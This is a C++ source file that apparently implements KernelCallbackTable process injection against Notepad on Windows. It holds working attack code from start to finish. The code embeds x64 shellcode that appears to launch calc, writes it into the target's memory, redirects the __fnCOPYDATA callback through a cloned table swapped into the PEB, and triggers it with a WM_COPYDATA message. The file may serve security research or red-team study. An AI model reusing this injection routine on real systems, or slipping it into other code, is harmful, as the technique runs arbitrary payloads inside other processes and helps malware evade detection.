#include <Windows.h>
#include <TlHelp32.h>
#include <iostream>
#include "resolve.h"

using namespace std;

unsigned char shellcode[] = "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x00";

int getPIDbyProcName(const string& procName) {
    int pid = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);
    if (Process32FirstW(hSnap, &pe32) != FALSE) {
        wstring wideProcName(procName.begin(), procName.end());
        do {
            if (_wcsicmp(pe32.szExeFile, wideProcName.c_str()) == 0) {
                pid = pe32.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnap, &pe32) != FALSE);
    }

    CloseHandle(hSnap);
    return pid;
}


HWND getHWNDbyPID(DWORD pid) {
    HWND hWnd = NULL;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnap == INVALID_HANDLE_VALUE)
        return NULL;

    THREADENTRY32 te32 = { sizeof(THREADENTRY32) };
    if (Thread32First(hSnap, &te32)) {
        do {
            if (te32.th32OwnerProcessID == pid) {
                EnumThreadWindows(te32.th32ThreadID, [](HWND hwnd, LPARAM lp) -> BOOL {
                    if (IsWindowVisible(hwnd)) {
                        *(HWND*)lp = hwnd;
                        return FALSE;
                    }
                    return TRUE;
                    }, (LPARAM)&hWnd);

                if (hWnd) break;
            }
        } while (Thread32Next(hSnap, &te32));
    }

    CloseHandle(hSnap);
    return hWnd;
}

int main(){
	// Get target process id
    DWORD pid = getPIDbyProcName("Notepad.exe");

    // Open Process
    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, false, pid);
    if (pid == 0) {
        cout << "Error opening target process " << endl;
        return -1;
    }

	// Get PEB
    NtQueryInformationProcess_t NtQueryInformationProcess =
        reinterpret_cast<NtQueryInformationProcess_t>(GetProcAddress(GetModuleHandleA("ntdll.dll"),"NtQueryInformationProcess"));

    PROCESS_BASIC_INFORMATION pbi{};
    ULONG retLen = 0;

    NTSTATUS status = NtQueryInformationProcess(hProc, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
    if (status != 0){
        cout << "Failed to query process information. NTSTATUS: " << status << endl;
        return -2;
    }

    PVOID pebAddress = pbi.PebBaseAddress;

	// Read KernelCallbackTable from the PEB 
    PVOID KernelCallbackTable;
    SIZE_T bytesRead = 0;
    if (!ReadProcessMemory(hProc, (PBYTE)pebAddress + offsetof(_CUSTOM_PEB, KernelCallbackTable), &KernelCallbackTable, sizeof(PVOID), &bytesRead)) {
        cout << "Error reading KernelCallbackTable " << endl;
        return -3;
    }

	// Read KernelCallbackTable structure from the target process
    KERNELCALLBACKTABLE targetKCT;
    if (!ReadProcessMemory(hProc, KernelCallbackTable, &targetKCT, sizeof(targetKCT), &bytesRead)){
        cout << "Failed to read KernelCallbackTable structure. Error: " << GetLastError();
        return -4;
    }

	// Allocate remote buffer
    LPVOID allocMem = VirtualAllocEx(hProc, NULL, sizeof(shellcode), MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if(!allocMem){
        cout << "Error allocating memory " << endl;
        return -5;
    }

	//Write payload to the remote buffer
    SIZE_T written1;
    if (!WriteProcessMemory(hProc, allocMem, shellcode, sizeof(shellcode), &written1)) {
        cout << "Error writting shellcode " << endl;
        return -6;
    }

	// Modify __fnCOPYDATA in the KernelCallbackTable, pointing our remote buffer
    targetKCT.__fnCOPYDATA = (ULONG_PTR) allocMem;
    cout << "__fnCOPYDATA now points to " << allocMem;

	// Clone modified KernelCallbackTable
    LPVOID memSpaceClonedKCT = VirtualAllocEx(hProc, NULL, sizeof(targetKCT), MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!memSpaceClonedKCT) {
        cout << "Error allocating memory for clone table" << endl;
        return -7;
    }

    if (!WriteProcessMemory(hProc, memSpaceClonedKCT, &targetKCT, sizeof(targetKCT), NULL)) {
        cout << "Error writting memory for clone table" << endl;
        return -8;
    }

    PVOID newTable = memSpaceClonedKCT;
	// Update PEB KernelCallbackTable to cloned KernelCallbackTable
    if (!WriteProcessMemory(hProc, (PBYTE)pebAddress + offsetof(_CUSTOM_PEB, KernelCallbackTable), &newTable, sizeof(newTable), &bytesRead)) {
        cout << "Error writting the modified kernel table to the target PEB" << endl;
        return -9;
    }


	// Ensure Memory Protection for Payload ???
    // this is a virtualprotect call on: offsetof(PEB, KernelCallbackTable). But atp I think thats not necessary

    
	// Trigger the payload 
    // SendMessage, or interact with the notepad process
    // Find Notepad HWND by PID
    struct FindData { DWORD pid; HWND hwnd; };
    FindData fd = { pid, NULL};
    
    HWND hWnd = getHWNDbyPID(pid);
    if (!hWnd) {
        cout << "Notepad HWND not found" << endl;
        return -11;
    }

    COPYDATASTRUCT cds = {};
    cds.dwData = 1;
    cds.cbData = sizeof("pwnd");
    cds.lpData = (PVOID)"pwnd";

    cout << "Sending WM_COPYDATA to HWND " << hWnd << endl;
    SendMessageW(hWnd, WM_COPYDATA, (WPARAM)NULL, (LPARAM)&cds);

    return 0;
}

